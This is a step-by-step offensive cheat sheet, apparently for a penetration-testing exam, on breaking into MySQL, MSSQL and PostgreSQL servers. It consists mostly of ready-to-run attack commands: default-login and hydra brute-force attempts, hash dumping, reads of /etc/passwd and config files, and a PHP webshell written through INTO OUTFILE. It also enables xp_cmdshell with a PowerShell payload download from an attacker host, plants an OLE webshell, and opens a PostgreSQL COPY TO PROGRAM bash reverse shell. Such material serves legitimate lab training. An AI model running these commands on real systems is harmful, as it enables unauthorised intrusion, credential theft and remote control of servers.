> **Purpose:** three database engines, one page, because the exam question is always the same: can I log in, what can this account read, and can it run a command? MySQL, MSSQL and PostgreSQL each have a different default, a different file-read primitive, and a different route from query to shell.

## Detect databases

### Step 01 — Fingerprint the database ports

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -Pn -sV -p1433,3306,5432 <TARGET_IP>
nmap -p1433 --script ms-sql-info,ms-sql-empty-password <TARGET_IP>
nmap -p3306 --script mysql-info,mysql-empty-password <TARGET_IP>
nmap -p5432 --script pgsql-brute --script-args userdb=<USERLIST>,passdb=<WORDLIST> <TARGET_IP>
```

**Look for:** the engine and version, default-instance names, and an empty-password result.
**Decision:** 3306 → Step 02. 1433 → Step 06. 5432 → Step 10.
**Next:** the matching engine section.
**Common mistake:** scanning only the default port. MSSQL named instances live on dynamic ports; use `-p-` after the first sweep.
**Evidence:** the version banner and any default-credential hit.

## MySQL

### Step 02 — Try anonymous and default logins

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
mysql -u root -h <TARGET_IP>
mysql -u root --password= -h <TARGET_IP>
mysql -u root -p -h <TARGET_IP>
```

**Look for:** a prompt without a password, or `Access denied` that tells you the account exists.
**Decision:** login succeeds → Step 03. `Access denied` with `root@localhost` only → you need a local account or a config file.
**Next:** Step 03.
**Common mistake:** omitting `-h`. Without it the client tries the local socket and the error has nothing to do with the target.
**Evidence:** the login result and the account/host pair it accepted.

### Step 03 — Enumerate with the account you have

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
mysql -u <USERNAME> -p'<PASSWORD>' -h <TARGET_IP> -e "SHOW DATABASES;"
mysql -u <USERNAME> -p'<PASSWORD>' -h <TARGET_IP> -e "SELECT @@version, user();"
mysql -u <USERNAME> -p'<PASSWORD>' -h <TARGET_IP> -e "SELECT user, host, plugin, authentication_string FROM mysql.user;"
```

```sql
SHOW DATABASES;
USE <DATABASE>;
SHOW TABLES;
DESCRIBE users;
SELECT * FROM users LIMIT 10;
SHOW GRANTS;
SELECT @@datadir, @@version_compile_os, @@hostname;
```

**Look for:** application schemas, password hashes in `mysql.user`, and `FILE` or `SUPER` in `SHOW GRANTS`.
**Decision:** `FILE` privilege → Step 04. Credentials in an application table → reuse them against SSH or the app.
**Next:** Step 04 or credential reuse.
**Common mistake:** stopping at `SHOW DATABASES`. The value is in the application tables and the grants.
**Evidence:** the schema list, the user/hash rows, and the grant output.

### Step 04 — Read and write files as the database user

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```sql
SHOW VARIABLES LIKE 'secure_file_priv';
SELECT LOAD_FILE('/etc/passwd');
SELECT LOAD_FILE('/var/www/html/config.php');
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/cmd.php';
```

**Look for:** `secure_file_priv` empty (any path), a readable `/etc/passwd`, or an application config with database credentials.
**Decision:** `LOAD_FILE` works → read configs and keys. `secure_file_priv` set to a directory → only that directory is readable or writable.
**Next:** Step 05.
**Common mistake:** assuming `LOAD_FILE` needs `FILE` only. It also needs the server process to be able to read the path, and `secure_file_priv` must allow it.
**Evidence:** the variable value and the file content you recovered.

### Step 05 — Dump, crack, and reuse

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
mysqldump -u <USERNAME> -p'<PASSWORD>' -h <TARGET_IP> --all-databases --routines --triggers > dump.sql
mysql -u <USERNAME> -p'<PASSWORD>' -h <TARGET_IP> < dump.sql
hydra -l root -P <WORDLIST> <TARGET_IP> mysql
hydra -L <USERLIST> -P <WORDLIST> <TARGET_IP> mysql
grep -Eria "DB_|mysql|password" /var/www/ 2>/dev/null
```

**Look for:** a full dump, a password that also works on SSH, or connection strings in a webroot.
**Decision:** dump obtained → search it for hashes and credentials. A credential works elsewhere → move to that service.
**Next:** the Passwords or SSH page.
**Common mistake:** cracking every hash before checking whether the plaintext is sitting in a config file.
**Evidence:** the dump filename, the credential source, and the service it opened.

## MSSQL

### Step 06 — Fingerprint MSSQL and test the SA default

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -p1433 --script ms-sql-info,ms-sql-empty-password <TARGET_IP>
impacket-mssqlclient <DOMAIN>/<USERNAME>:'<PASSWORD>'@<TARGET_IP> -windows-auth
sqsh -S <TARGET_IP> -U <USERNAME> -P '<PASSWORD>' -h
sqlcmd -S <TARGET_IP> -U <USERNAME> -P '<PASSWORD>'
```

**Look for:** the instance name, version, and a successful login as `sa` or a domain account.
**Decision:** login works → Step 07. `Login failed` → try SQL authentication without `-windows-auth`, then local accounts.
**Next:** Step 07.
**Common mistake:** using `-windows-auth` against an instance that only accepts SQL logins, or the reverse.
**Evidence:** the instance info and the accepted login.

### Step 07 — Enumerate role, databases, and permissions

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```sql
SELECT @@version;
SELECT SYSTEM_USER;
SELECT IS_SRVROLEMEMBER('sysadmin');
SELECT name FROM master.dbo.sysdatabases;
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```

```sql
USE <DATABASE>;
SELECT table_name FROM INFORMATION_SCHEMA.TABLES;
SELECT * FROM users;
```

**Look for:** `1` from `IS_SRVROLEMEMBER`, application tables with credentials, and server-level permissions.
**Decision:** sysadmin → Step 08. Not sysadmin → Step 09 (impersonation and linked servers).
**Next:** Step 08 or Step 09.
**Common mistake:** assuming a valid login is sysadmin. The role check decides which exploit path exists.
**Evidence:** the version, role result, database list, and any credential rows.

### Step 08 — Enable xp_cmdshell

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'powershell -c IEX(New-Object Net.WebClient).DownloadString("http://<ATTACKER_IP>/rev.ps1")';
```

```text
# inside impacket-mssqlclient
enable_xp_cmdshell
xp_cmdshell whoami
```

**Look for:** a command result under the SQL service account, usually `NT SERVICE\MSSQLSERVER`.
**Decision:** command execution → capture proof and enumerate locally. `xp_cmdshell` blocked by policy → Step 09 or the OLE write path.
**Next:** local privilege escalation.
**Common mistake:** enabling the procedure and expecting SYSTEM. The service account is privileged but not SYSTEM; escalate from there.
**Evidence:** the `whoami` output and the exact commands that enabled the feature.

### Step 09 — Impersonate or pivot through a linked server

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```sql
SELECT DISTINCT b.name FROM sys.server_permissions a
JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER;
REVERT;
```

```sql
SELECT srvname, isremote FROM sysservers;
SELECT name, is_linked FROM sys.servers;
EXECUTE('select @@servername, system_user, is_srvrolemember(''sysadmin'')') AT [<TARGET_HOST>];
EXECUTE('EXEC xp_cmdshell ''whoami''') AT [<TARGET_HOST>];
```

**Look for:** an account you may impersonate, or a linked server whose credentials are more privileged than yours.
**Decision:** impersonation works → rerun Step 08 as `sa`. A linked server answers → execute there and record the second host.
**Next:** Step 08 on the new context.
**Common mistake:** forgetting `REVERT`. The context change persists for the session and confuses later queries.
**Evidence:** the impersonation grant, the linked-server list, and the remote `whoami`.

### Step 10 — Read files and write a webshell through OLE

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```sql
SELECT * FROM OPENROWSET(BULK N'C:/Windows/System32/drivers/etc/hosts', SINGLE_CLOB) AS Contents;
```

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;
DECLARE @OLE INT, @FileID INT;
EXECUTE sp_OACreate 'Scripting.FileSystemObject', @OLE OUT;
EXECUTE sp_OAMethod @OLE, 'OpenTextFile', @FileID OUT, 'c:\inetpub\wwwroot\proof.txt', 8, 1;
EXECUTE sp_OAMethod @FileID, 'WriteLine', Null, 'write-test';
EXECUTE sp_OADestroy @FileID;
EXECUTE sp_OAMethod @OLE, 'CopyFile', Null, 'C:\Windows\Temp\cmd.aspx', 'C:\inetpub\wwwroot\cmd.aspx';
EXECUTE sp_OADestroy @OLE;
```

**Look for:** a successful file read, then a file write under the webroot.
**Decision:** write succeeds → request the webshell over HTTP. OLE disabled → use `xp_cmdshell` to copy a file instead.
**Next:** the HTTP page for the webshell.
**Common mistake:** writing to a path the SQL service account cannot reach. Check the webroot and the service account first.
**Evidence:** the file-read output and the HTTP response from the planted file.

## PostgreSQL

### Step 11 — Log in and enumerate

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
psql -h <TARGET_IP> -U postgres
psql -h <TARGET_IP> -U postgres -d postgres
psql "postgresql://<USERNAME>:<PASSWORD>@<TARGET_IP>:5432/<DATABASE>"
PGPASSWORD='<PASSWORD>' psql -h <TARGET_IP> -U <USERNAME> -d <DATABASE>
```

```text
\du
\l
\dt
\dn
\c <DATABASE>
\x
SELECT current_user, session_user;
SELECT usename, usesuper FROM pg_user;
SELECT table_schema, table_name FROM information_schema.tables;
```

**Look for:** a `postgres` superuser login, application tables with credentials, and the superuser flag.
**Decision:** superuser → Step 12. Normal account → dump the tables and reuse credentials.
**Next:** Step 12 or credential reuse.
**Common mistake:** forgetting `-d`. Some servers reject a connection without a database name.
**Evidence:** the role list, database list, and any credential rows.

### Step 12 — Superuser file access and command execution

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```sql
SELECT pg_read_file('/etc/passwd');
SELECT pg_read_file('/var/www/html/config.php');
SELECT pg_ls_dir('/var/www/html');
COPY (SELECT 'probe') TO '/tmp/probe';
COPY (SELECT '') TO PROGRAM 'id > /tmp/pg_out';
SELECT pg_read_file('/tmp/pg_out');
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'whoami';
SELECT * FROM cmd_exec;
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/<ATTACKER_IP>/<LOCAL_PORT> 0>&1"';
```

**Look for:** file content returned, or `whoami` output in `cmd_exec`.
**Decision:** `COPY ... TO PROGRAM` works → command execution as the `postgres` user. Only `pg_read_file` works → read configs and credentials.
**Next:** local privilege escalation from the database account.
**Common mistake:** assuming `pg_read_file` is enough for a shell. It is not; `COPY ... TO PROGRAM` is the execution primitive.
**Evidence:** the file content or command output and the SQL that produced it.

## Decision tree

| Port | First test | Escalation |
| --- | --- | --- |
| 3306 | `mysql -u root -h` (Step 02) | `LOAD_FILE` / `OUTFILE` (Step 04) |
| 1433 | `mssqlclient -windows-auth` (Step 06) | `xp_cmdshell`, impersonation, linked servers (Steps 08-09) |
| 5432 | `psql -U postgres` (Step 11) | `COPY ... TO PROGRAM` (Step 12) |
| Any | Credentials in an app table | Reuse on SSH, SMB, or the web app |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| MySQL `Access denied` for `root@%` | Host-based grant | Try `root@localhost` from the target, or read the app config |
| `LOAD_FILE` returns NULL | `secure_file_priv` or no `FILE` privilege | Check the variable and `SHOW GRANTS` |
| MSSQL TLS or login error | Wrong auth mode or old encryption | Try without `-windows-auth`; add `-ssl` variants |
| `xp_cmdshell` still disabled | Policy or missing sysadmin | Check the role; try impersonation |
| `psql` asks for a password forever | Wrong auth method | Use the URI form or `PGPASSWORD` |
| PostgreSQL `COPY` permission denied | Not superuser | Look for another role or credential |

## Evidence

- Engine and version for every open database port.
- The login and role that worked, with `sysadmin` or superuser status.
- The database and table that held credentials.
- File-read output and the path it came from.
- Command-execution output and the account it ran as.

## References

- `man mysql`, `man psql`, `impacket-mssqlclient -h`.
- HackTricks, SQL databases: <https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-mssql.html>

## Verification note

Commands were adapted from the private lotus-vault field notes. `mysql`, `mysqldump`, `psql`, `sqsh`, and `impacket-mssqlclient` are installed on the audit host; `sqlcmd` is not, so that alternative is **Environment Dependent**. Nothing was run against a live database, so every step is **Documented**. The impersonation, linked-server, OLE-write, and PostgreSQL execution steps are marked **Advanced** and are configuration dependent.
